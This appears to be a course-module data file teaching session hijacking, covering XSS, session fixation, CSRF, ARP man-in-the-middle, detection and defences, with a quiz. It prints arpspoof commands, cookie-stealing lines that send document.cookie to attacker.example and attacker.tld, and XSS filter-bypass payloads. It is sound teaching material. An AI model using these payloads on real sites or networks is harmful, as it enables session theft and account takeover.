RS.chapter("network-attacks", "session-hijacking", {
  lead: "How an attacker becomes you on a website without your password, by stealing or fixing your session. You follow a school forum where a student takes over the moderator's account.",

  /* Paste a YouTube link here to show the Video section. Empty = hidden. */
  youtube: "",

  course: [
    {
      title: "Sessions, and what it means to hijack one",
      source: "Chapter 3, slides 3 and 4",
      html: `
<p>HTTP has no memory: each request stands alone. To know that a request comes from a logged-in user, the server gives the browser a <b>session identifier</b> (SID) after login, and the browser returns it with every request, usually in a <b>cookie</b> (or a bearer token / JWT<small>, JSON Web Token: a signed text that proves who you are</small>).</p>
<p>The SID <i>is</i> the proof of who you are. So:</p>
<blockquote style="border-left:4px solid var(--module);padding-left:12px;margin:0 0 14px">A <b>session hijack</b> is any way an attacker obtains or uses a valid SID, to act as the authenticated user.</blockquote>
<p>No password is needed. Possessing the token is enough. The security goal is therefore to make <b>possession of the token alone insufficient</b>, or its theft quickly detected and revoked.</p>
<p>Our fictional target is <b>forum.school.example</b>: students post messages, and a <b>moderator</b> approves them. The attacker is a student who wants the moderator's rights. Everything here is a simulation.</p>`
    },
    {
      title: "The many ways in",
      source: "Chapter 3, slides 5 and 6",
      html: `
<p>Session hijacking is a family of attacks. The lecture sorts them three ways.</p>
<div class="scroll"><table class="stack"><thead><tr><th>By</th><th>Kinds</th></tr></thead><tbody>
<tr><td><b>Activity</b></td><td><b>Passive</b>: capture the token without changing traffic (sniffing). <b>Active</b>: change traffic or state in flight (MITM injection<small>; Man In The Middle: the attacker stands between two machines</small>).</td></tr>
<tr><td><b>Layer</b></td><td><b>Network/link</b>: ARP spoofing, rogue DHCP/AP. <small><b>ARP</b>, Address Resolution Protocol, finds the MAC address of an IP address. <b>DHCP</b>, Dynamic Host Configuration Protocol, gives the IP addresses. An <b>AP</b> is a Wi-Fi access point.</small> <b>Transport</b>: TCP sequence injection (legacy). <b>Application</b>: XSS, session fixation, CSRF, token replay. <small><b>XSS</b>, Cross-Site Scripting: the code of the attacker runs in your browser. <b>CSRF</b>, Cross-Site Request Forgery: another site makes your browser send a request.</small></td></tr>
<tr><td><b>Vector</b></td><td>Cookie theft (by JavaScript or on the network), token in a URL, predictable token, session fixation, TLS downgrade (sslstrip). <small><b>TLS</b>, Transport Layer Security, is the encryption of HTTPS.</small></td></tr>
</tbody></table></div>
<p>The network-layer routes (ARP, rogue DHCP) are the sniffing and spoofing chapter, put to a new purpose: steal the cookie off the wire. This chapter focuses on the <b>application-layer</b> routes, which work even over HTTPS, because they attack the browser and the application, not the link.</p>
<h4>Man in the middle with ARP (slide 8)</h4>
<p>The attacker poisons the ARP caches of the victim and of the gateway, and switches on <b>IP forwarding</b> on its own machine. The victim stays connected and notices nothing, while every packet passes through the attacker. These are the commands of the lecture, with the addresses of our fictional lab. Use them only there.</p>
<pre><code>sudo sysctl -w net.ipv4.ip_forward=1
sudo arpspoof -i eth0 -t 10.20.40.10 10.20.40.1
sudo arpspoof -i eth0 -t 10.20.40.1 10.20.40.10</code></pre>
<p>The false entries expire, so the attacker repeats them. This repetition is what the defender sees: one MAC address <small>(Media Access Control: the hardware address of a network card)</small> claims two IP addresses, again and again. If the site still accepts HTTP, the attacker can add <b>SSL stripping</b> <small>(Secure Sockets Layer: the old name of TLS)</small>. HTTPS everywhere stops this route.</p>
<h4>TCP sequence prediction (slide 12)</h4>
<p>An old attack. The attacker guesses the next <b>TCP sequence number</b> and injects false packets into an open session, to give a command or to break the session. Random starting numbers, NAT <small>(Network Address Translation: one public address for many machines)</small> and TLS have almost ended it.</p>`
    },
    {
      title: "Cross-site scripting (XSS)",
      source: "Chapter 3, slides 9 and 48",
      html: `
<p><b>XSS</b> happens when an application puts <b>user input</b> into a page <b>without sanitising it</b>, so the input is run as code in the victim's browser. The script then executes <b>inside the victim's session</b>, with access to their cookies and tokens.</p>
<div class="scroll"><table class="stack"><thead><tr><th>Type</th><th>Where the payload lives</th><th>Who is hit</th></tr></thead><tbody>
<tr><td><b>Stored (persistent)</b></td><td>Saved on the server, e.g. a forum message, and served to everyone who views it</td><td>Many users</td></tr>
<tr><td><b>Reflected</b></td><td>Bounced straight back from a request, e.g. a search term in the page</td><td>One victim, per link</td></tr>
<tr><td><b>DOM-based</b> <small>(Document Object Model: the page in the memory of the browser)</small></td><td>The page's own JavaScript writes input into the page; it never reaches the server</td><td>One victim, per link</td></tr>
</tbody></table></div>
<p>On the forum, the attacker posts a message. If the message is shown to the moderator <b>as written</b>, any script in it runs in the moderator's browser. That is <b>stored</b> XSS, and it is the worst kind, because it waits for a privileged user to come and read it.</p>
<div class="extra"><p><b>Note on DOM XSS.</b> When the page itself reads part of the URL (for example the part after <code>#</code>) and writes it into the page with <code>innerHTML</code>, the injection happens entirely in the browser. The <code>#</code> fragment is never sent to the server, so a server-side filter never sees it.</p></div>`
    },
    {
      title: "From XSS to a stolen session",
      source: "Chapter 3, slides 9 and 11; TP4 exercise 1",
      html: `
<p>Why is XSS so dangerous for sessions? Because a script in the page can read the cookie and send it away:</p>
<pre><code>new Image().src = 'https://attacker.example/c?' + document.cookie;</code></pre>
<p>This makes the browser fetch an image from the attacker's server, with the cookie glued to the address. The attacker reads it in their web-server log. The first video shows the whole path.</p>
<p>The single most important defence here is the <b>HttpOnly</b> cookie attribute. A cookie marked HttpOnly is <b>hidden from JavaScript</b>: <code>document.cookie</code> no longer contains it, so the script above gets nothing.</p>
<p><b>But HttpOnly is not the end.</b> It stops the <b>theft</b> of the cookie, not the <b>use</b> of the session. A script running in the forum's page, in the moderator's browser, can still send requests that the browser attaches the cookie to automatically. It can approve its own post, or promote the attacker, acting as the moderator without ever reading the cookie. HttpOnly closes one door, not the room.</p>`
    },
    {
      title: "Why a simple filter is not enough",
      source: "2025/2026 exam, exercise 2; TP4 exercise 1",
      html: `
<p>Developers often try to stop XSS by filtering dangerous characters or tags. These filters are famously easy to get wrong.</p>
<h4>The exam's patch</h4>
<p>A forum escaped <code>&lt;</code> and <code>&gt;</code> into <code>&amp;lt;</code> and <code>&amp;gt;</code>, which blocks <code>&lt;script&gt;</code>. But the user input was placed <b>inside an HTML attribute</b>, and quotes were <b>not</b> escaped:</p>
<pre><code>&lt;div data-user='<b>USERINPUT</b>'&gt;</code></pre>
<p>So the attacker never needs a <code>&lt;</code>. They supply a quote to break out of the attribute and add an event handler:</p>
<pre><code>' onmouseover="new Image().src='https://attacker.tld/?c='+document.cookie"</code></pre>
<p>When anyone hovers over the element, the cookie leaves. The lesson: escaping must fit the <b>context</b> (HTML text, attribute, URL, JavaScript), and quotes matter.</p>
<h4>Filters that strip tags</h4>
<p>A rule that removes <code>&lt;script&gt;</code> is weaker still:</p>
<ul>
<li>Other tags run JavaScript: <code>&lt;img src=x onerror="..."&gt;</code> needs no script tag at all.</li>
<li>Removing a tag once can <b>re-form another</b>: <code>&lt;scr&lt;script&gt;ipt&gt;</code> becomes <code>&lt;script&gt;</code> after the inner one is deleted.</li>
<li>A rule that blocks the text <code>document.cookie</code> is dodged with <code>document['cookie']</code>.</li>
</ul>
<p>The right defence is not a blocklist but <b>context-aware output encoding</b> (or a framework that does it) and a <b>Content Security Policy</b>. Validate input, but encode on output.</p>`
    },
    {
      title: "Session fixation",
      source: "Chapter 3, slide 10; TD4 question 2",
      html: `
<p>Instead of stealing a token after login, the attacker can <b>plant one before</b> login.</p>
<ol>
<li>The attacker obtains or simply chooses a session identifier, say <code>a91f04c2…</code>.</li>
<li>They make the victim's browser use it, for example with a login link that carries it: <code>…/login?sid=a91f04c2…</code>.</li>
<li>The victim logs in. If the application <b>does not create a new SID at login</b>, the session <code>a91f04c2…</code> now belongs to the logged-in victim.</li>
<li>The attacker already knows that SID, so they are now in the victim's session.</li>
</ol>
<p>The second video shows this. The root cause is a single missing step, and so is the fix: <b>regenerate the session identifier on authentication</b> (and on any privilege change). A SID held before login must never survive login.</p>
<p>This is also why a SID must <b>never travel in a URL</b>: URLs are saved in browser history, server logs and the <code>Referer</code> header sent to other sites, so a SID in a URL leaks in several ways at once.</p>`
    },
    {
      title: "Cross-site request forgery (CSRF)",
      source: "Chapter 3, slide 48; TD4 question 5",
      html: `
<p>CSRF does not steal the session at all. It <b>abuses the browser's habit</b> of attaching the cookie to every request to a site, whoever caused the request.</p>
<p>The attacker puts a crafted link or hidden form on their own page. When a logged-in victim is lured to it, their browser sends a request to the real site <b>with the session cookie attached</b>, and the site performs the action as the victim: transfer money, change the email, promote an account.</p>
<h4>The <code>SameSite</code> cookie attribute</h4>
<p><code>SameSite</code> controls when the browser attaches the cookie to a request started by another site:</p>
<ul>
<li><b>Strict</b>: never on any cross-site request.</li>
<li><b>Lax</b>: not on a background sub-request (such as an <code>&lt;img&gt;</code>), but still on a <b>top-level navigation</b> (the victim clicking a link). So a Lax cookie still allows a GET-based CSRF through a clicked link.</li>
<li><b>None</b>: always (requires Secure).</li>
</ul>
<p>Defences, together: a state-changing action must be a <b>POST</b>, never a GET; it must carry a secret <b>anti-CSRF token</b> that the server checks; and the cookie should be <code>SameSite=Strict</code> where possible.</p>`
    },
    {
      title: "Where tokens leak, and cookie attributes",
      source: "Chapter 3, slides 11 and 49",
      html: `
<p>Many hijacks need no cleverness: the token was simply left somewhere readable.</p>
<div class="scroll"><table class="stack"><thead><tr><th>Placed in…</th><th>Exposed to…</th></tr></thead><tbody>
<tr><td>A URL / query string</td><td>Browser history, server logs, the <code>Referer</code> header</td></tr>
<tr><td><code>localStorage</code></td><td>Any JavaScript on the page, so any XSS</td></tr>
<tr><td>A cookie without HttpOnly</td><td>JavaScript, so any XSS</td></tr>
<tr><td>Plain HTTP (no TLS)</td><td>Anyone sniffing the network</td></tr>
</tbody></table></div>
<h4>The three cookie attributes to know</h4>
<div class="scroll"><table class="stack"><thead><tr><th>Attribute</th><th>What it does</th><th>Stops</th></tr></thead><tbody>
<tr><td><b>HttpOnly</b></td><td>Hides the cookie from JavaScript</td><td>Theft by XSS</td></tr>
<tr><td><b>Secure</b></td><td>Sends the cookie only over HTTPS</td><td>Theft by sniffing</td></tr>
<tr><td><b>SameSite</b></td><td>Limits sending on cross-site requests</td><td>CSRF</td></tr>
</tbody></table></div>
<p>Together with <b>server-side storage</b>, <b>regeneration on login</b> and <b>invalidation on logout</b>, these are the core of safe session management.</p>`
    },
    {
      title: "Detecting a stolen session",
      source: "Chapter 3, slides 14 to 16; TP4 exercise 1",
      html: `
<p>A hijack rarely causes an error, so detection is about <b>noticing that the same session is behaving like two different people</b>. The server records, for each session, the attributes of every request and compares them with the session's baseline.</p>
<div class="scroll"><table class="stack"><thead><tr><th>Signal</th><th>Why it is suspicious</th></tr></thead><tbody>
<tr><td>Same SID from two <b>distant locations</b> within minutes</td><td>One person cannot be in both: impossible travel</td></tr>
<tr><td>The <b>user-agent</b> or browser language changes mid-session</td><td>On the forum: the moderator's session suddenly used by <code>curl</code>, not Firefox</td></tr>
<tr><td>The <b>device fingerprint</b> changes</td><td>A different machine is using the token</td></tr>
<tr><td>On the network: the same cookie from <b>different hosts</b>, or gratuitous ARP</td><td>A man in the middle or a replayed token</td></tr>
</tbody></table></div>
<p>When an anomaly score passes a threshold, the server can <b>invalidate the session</b> and force re-authentication. Keeping session events (creation, refresh, logout, anomalies) in <b>tamper-proof logs</b> lets analysts rebuild the timeline afterwards.</p>
<p>In large systems, machine learning and <b>user-behaviour analytics</b> (UEBA<small>, User and Entity Behaviour Analytics</small>) learn what a normal session looks like, and point out the others. On the network, an IDS <small>(Intrusion Detection System)</small> watches for repeated gratuitous ARP replies, false MAC addresses, and the same cookie from different hosts. No single sign is enough: good detection joins the data of the network, the logs of the application and the behaviour of the user.</p>`
    },
    {
      title: "Defence: a summary",
      source: "Chapter 3, slides 5, 10, 11, 14 and 49; TP4 exercise 1",
      html: `
<p>Match each defence to the attack it closes. No single one is enough; session security is the whole set.</p>
<div class="scroll"><table class="stack"><thead><tr><th>Defence</th><th>Closes</th></tr></thead><tbody>
<tr><td><b>HTTPS everywhere</b> (+ Secure cookie)</td><td>Sniffing the token off the network</td></tr>
<tr><td><b>HttpOnly cookie</b></td><td>Theft of the token by XSS</td></tr>
<tr><td><b>Context-aware output encoding</b> + CSP <small>(Content Security Policy: the site says which scripts may run)</small></td><td>XSS itself (the injection)</td></tr>
<tr><td><b>Regenerate the SID at login</b></td><td>Session fixation</td></tr>
<tr><td><b>Anti-CSRF token + SameSite + POST</b></td><td>CSRF</td></tr>
<tr><td><b>Tokens never in URLs; server-side storage</b></td><td>Token leakage through logs and Referer</td></tr>
<tr><td><b>Invalidate on logout; short lifetimes</b></td><td>Replay of an old token</td></tr>
<tr><td><b>Session telemetry + anomaly scoring</b></td><td>Detects and revokes a token already stolen</td></tr>
</tbody></table></div>
<p>The theme of the chapter: the password is not the only key. The <b>session</b> is a key too, and it must be protected from theft, from fixing, and from misuse, through all of its life.</p>`
    }
  ],

  videos: 2,

  summary: `
<div><h3>Session hijacking</h3><table><tbody>
<tr><td>Session</td><td>SID in a cookie = proof of who you are</td></tr>
<tr><td>Hijack</td><td>obtain or use a valid SID; no password</td></tr>
<tr><td>Theft</td><td>XSS, sniffing, token in URL/localStorage</td></tr>
<tr><td>Fixation</td><td>plant a known SID before login</td></tr>
<tr><td>CSRF</td><td>abuse the auto-sent cookie, cross-site</td></tr></tbody></table></div>
<div><h3>XSS</h3><table><tbody>
<tr><td>Stored</td><td>saved on server; hits many users</td></tr>
<tr><td>Reflected</td><td>bounced from a request; one victim</td></tr>
<tr><td>DOM</td><td>in the browser; never reaches server</td></tr>
<tr><td>Theft</td><td>document.cookie → attacker's server</td></tr>
<tr><td>Filter fails</td><td>&lt;img onerror&gt;, nested tags, document['cookie']</td></tr></tbody></table></div>
<div><h3>Key points</h3><ul>
<li>HttpOnly stops theft of the cookie, not use of the session by a script.</li>
<li>Escaping must fit the context; quotes matter in attributes.</li>
<li>Fixation fix: regenerate the SID at login.</li>
<li>CSRF fix: anti-CSRF token + SameSite + POST, not GET.</li>
<li>SID in a URL leaks via history, logs and Referer.</li></ul></div>
<div><h3>Cookie attributes and detection</h3><ul>
<li>HttpOnly (hide from JS), Secure (HTTPS only), SameSite (cross-site limit).</li>
<li>Regenerate at login, invalidate at logout, store server-side.</li>
<li>Detect: same SID from two places; user-agent or fingerprint changes mid-session.</li>
<li>On an anomaly: invalidate the session and re-authenticate.</li></ul></div>`,

  quiz: [
    { q: "What is a session identifier (SID)?", points: 1,
      options: ["The password of the user, in a form that the server can read", "A token, usually in a cookie, that ties requests to a logged-in user", "The private key that the server uses to open a TLS connection", "The IP address that the server saw during the login"], answer: [1],
      why: "After login the server issues a SID; the browser returns it with each request. Possessing it is proof of the session." },
    { q: "What does the HttpOnly cookie attribute do?", points: 1,
      options: ["Encrypts the cookie", "Sends the cookie only over HTTPS", "Hides the cookie from JavaScript", "Makes the cookie expire faster"], answer: [2],
      why: "HttpOnly removes the cookie from document.cookie, so a script injected by XSS cannot read it. (Secure is the HTTPS-only one.)" },
    { q: "Which type of XSS typically affects many users at once?", points: 1,
      options: ["Reflected (non-persistent)", "DOM-based (client side)", "Stored (persistent)", "None of them, XSS always has one victim"], answer: [2],
      why: "Stored XSS is saved on the server and served to everyone who views the page; reflected and DOM XSS target one victim per link." },
    { q: "In what context does an injected XSS script run?", points: 1,
      options: ["On the machine of the attacker, in a terminal", "Inside the victim's browser and session", "On the web server, with the rights of root", "In the database, when the row is read"], answer: [1],
      why: "The script executes in the victim's browser within their session, so it can reach their cookies, tokens and actions." },
    { q: "What is the fix for session fixation?", points: 1,
      options: ["Use a longer and more complex password", "Regenerate the session identifier at login", "Block all the cookies of the web site", "Send the identifier in the address, not in a cookie"], answer: [1],
      why: "If the SID is renewed at authentication, a value the attacker planted before login no longer matches the logged-in session." },
    { q: "What does CSRF abuse?", points: 1,
      options: ["The database accepts a short password from any machine on the network", "The browser adds the cookie to every request to the site, whoever caused it", "The server leaves a port open that has no password at all", "The program writes more data than its buffer can hold"], answer: [1],
      why: "The attacker makes the victim's browser send a request to the real site; the browser attaches the session cookie, so the action runs as the victim." },
    { q: "Where should a session token never be placed?", points: 1,
      options: ["In a cookie", "In server-side storage", "In a URL or query string", "In an HttpOnly cookie"], answer: [2],
      why: "A token in a URL is exposed through browser history, server logs and the Referer header sent to other sites." },
    { q: "In DOM-based XSS, where does the injection happen?", points: 1,
      options: ["On the server, where the comment is saved in the database", "In the browser, where the page writes input into the page itself", "In the router, where the packet is changed on its way", "In the TLS handshake, where the key is replaced by another one"], answer: [1],
      why: "The page's own JavaScript puts input (often a URL fragment after #) into the DOM. It can happen without the payload ever reaching the server." },
    { q: "A session cookie is HttpOnly, and an XSS script runs in the victim's page. Which statement is true?", points: 2,
      options: ["The script can read the cookie, but the browser refuses to send it to another site", "The script cannot read the cookie, but can still send requests that act as the user", "The script can do nothing at all, because the session is protected", "The script does not run, because HttpOnly also blocks foreign code"], answer: [1],
      why: "HttpOnly hides the cookie from JavaScript, so it cannot be stolen, but a script in the page can still make requests the browser attaches the cookie to. HttpOnly stops theft, not use." },
    { q: "A filter removes <script> and </script> tags from messages. Which payloads can still run JavaScript?", points: 2,
      options: ["<img src=x onerror=\"...\">, using an event handler and no script tag", "<scr<script>ipt>...</scr</script>ipt>, where removing the inner tag re-forms the outer", "<script>...</script>, written exactly as the filter expects it", "A payload using document['cookie'] instead of document.cookie to dodge a text rule"], answer: [0, 1, 3],
      why: "Other tags (img/onerror) need no script tag; nesting re-forms a tag after one is removed; and bracket notation dodges a rule that matches the text document.cookie. When a normal script tag is removed, only harmless text stays." },
    { q: "A patch escapes < and > but not quotes, and the input is placed inside an HTML attribute (data-user='INPUT'). Why is it still vulnerable to XSS?", points: 2,
      options: ["Because escaping < and > makes the browser read the text a second time", "Because a quote can close the attribute, and then add an event such as onmouseover", "Because an attribute is always executed as code by the browser", "Because the database keeps the original text without any encryption"], answer: [1],
      why: "Inside an attribute the attacker needs no angle brackets: a quote ends the attribute and an event handler (onmouseover) runs the script. Encoding must match the context, and quotes matter." },
    { q: "An attacker sends a victim a link login?sid=KNOWN, the victim logs in, and the server does not change the SID. What has happened?", points: 2,
      options: ["Nothing special: the SID is long and random, so the attacker cannot use it", "Session fixation: the attacker's known SID is now the victim's authenticated session", "A SQL injection: the value of sid reached a query without any control", "A denial of service: two people cannot use the same session, so it closes"], answer: [1],
      why: "The victim logged in onto a session identifier the attacker chose, so the attacker already knows the SID of the authenticated session." },
    { q: "Which measures together defend against CSRF?", points: 2,
      options: ["An anti-CSRF token checked by the server", "Requiring POST for state-changing actions, not GET", "Setting the session cookie SameSite=Strict", "Storing the token in localStorage"], answer: [0, 1, 2],
      why: "A secret per-request token, POST-only actions and a SameSite cookie each block the forged cross-site request. localStorage does not help and exposes the token to XSS." },
    { q: "A server sees one session identifier used from two distant countries within minutes, and the user-agent switches from Firefox to curl. What is the best reading?", points: 2,
      options: ["Normal behaviour: one person can travel and change the browser", "Likely session hijacking: the token is being reused by another actor", "A DNS mistake: the name of the site points to two different servers", "A weak password: it is too short, so two people chose the same one"], answer: [1],
      why: "Impossible travel and a mid-session change of user-agent or fingerprint are classic signs that the session token has been stolen and reused." }
  ]
});
